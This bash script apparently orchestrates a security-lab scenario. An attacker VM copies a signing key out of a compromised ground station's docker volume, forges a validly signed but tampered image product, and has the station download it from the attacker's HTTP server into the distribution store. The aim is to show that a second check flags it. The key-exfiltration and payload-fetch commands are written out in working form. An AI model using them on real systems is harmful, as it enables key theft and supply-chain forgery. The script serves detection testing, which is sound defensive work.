#!/usr/bin/env bash
# S2 orchestration (run from the host, lab up). Attacker steals the signing key, forges a
# tampered-but-validly-signed product, and publishes it. Layer 1 PASSES it (valid signature);
# layer 2 catches the edit -> SUSPECTED.
#
#   bash run_s2.sh setup     # copy forge.py to the attacker, install deps
#   bash run_s2.sh steal     # exfiltrate the signing key from eo-ground to the attacker
#   bash run_s2.sh forge     # attacker builds a forged, validly-signed product
#   bash run_s2.sh inject     # publish it on the distribution server
#   bash run_s2.sh show      # show the receiver's verdict (PASSED / SUSPECTED)
#   bash run_s2.sh all       # steal + forge + inject + show
#   bash run_s2.sh cleanup   # remove the forged product and the stolen key copy
set -uo pipefail
LAB="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
V="/c/Program Files/Vagrant/bin/vagrant"
IMG="nginx:1.27-alpine"
STATE="$LAB/scenarios/s2_stolen_key/.last_id"
cd "$LAB" || exit 1
att () { timeout 120 "$V" ssh eo-attacker --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
gnd () { timeout 120 "$V" ssh eo-ground  --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
rcv () { timeout 120 "$V" ssh eo-receiver --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }

do_setup () {
  echo "copying forge.py to attacker + installing deps"
  B=$(base64 -w0 scenarios/s2_stolen_key/forge.py)
  att "echo $B | base64 -d > /tmp/forge.py && sudo apt-get install -y -q python3-cryptography >/dev/null 2>&1; python3 -c 'import PIL,numpy,cryptography;print(\"deps ok\")'"
}
do_steal () {
  echo "attacker exfiltrates the signing key from eo-ground (compromised signing station)"
  PEM=$(gnd "sudo docker run --rm -v eo-ground_keys:/k $IMG cat /k/signing_key.pem")
  B=$(printf '%s' "$PEM" | base64 -w0)
  att "echo $B | base64 -d > /tmp/stolen_key.pem && echo 'key stolen:' && head -1 /tmp/stolen_key.pem"
}
do_forge () {
  echo "attacker forges a tampered image and signs it with the stolen key"
  ID=$(att "python3 /tmp/forge.py --key /tmp/stolen_key.pem --upstream http://192.168.56.10:8080 --out /tmp/forged | tail -1")
  echo "$ID" | tee "$STATE"
}
do_inject () {
  ID=$(cat "$STATE" 2>/dev/null); [ -z "$ID" ] && { echo "run forge first"; return 1; }
  echo "publishing forged product $ID on the distribution server"
  # Transfert par HTTP (le PNG en base64 depasse la limite de ligne de commande de Windows) :
  # l'attaquant sert ses fichiers forges, la station compromise les telecharge.
  att "pkill -f '^python3 -m http.server 8090' 2>/dev/null; setsid nohup python3 -m http.server 8090 --directory /tmp/forged </dev/null >/tmp/serve.log 2>&1 & sleep 2; echo serving"
  gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'cd /d/products && for e in png manifest.json manifest.sig; do wget -q -O $ID.\$e.part http://192.168.56.66:8090/$ID.\$e && mv $ID.\$e.part $ID.\$e; done; ls $ID.* | wc -l'"
  att "pkill -f '^python3 -m http.server 8090' 2>/dev/null; echo stopped_serving"
}
do_show () {
  ID=$(cat "$STATE" 2>/dev/null)
  echo "waiting ~30s for the receiver to assess $ID ..."; sleep 30
  echo "--- receiver verdict for the forged product:"
  rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 300 | grep -F '$ID' | tail -3"
  echo "(expect: layer1=PASSED, verdict SUSPECTED -- the signature is genuine, the pixels are not)"
}

case "${1:-}" in
  setup) do_setup;; steal) do_steal;; forge) do_forge;; inject) do_inject;; show) do_show;;
  all) do_steal && do_forge && do_inject && do_show;;
  cleanup)
    ID=$(cat "$STATE" 2>/dev/null)
    [ -n "$ID" ] && gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'rm -f /d/products/$ID.*'"
    att "rm -f /tmp/stolen_key.pem /tmp/forged/* 2>/dev/null; echo cleaned"
    rm -f "$STATE";;
  *) echo "usage: bash run_s2.sh {setup|steal|forge|inject|show|all|cleanup}";;
esac
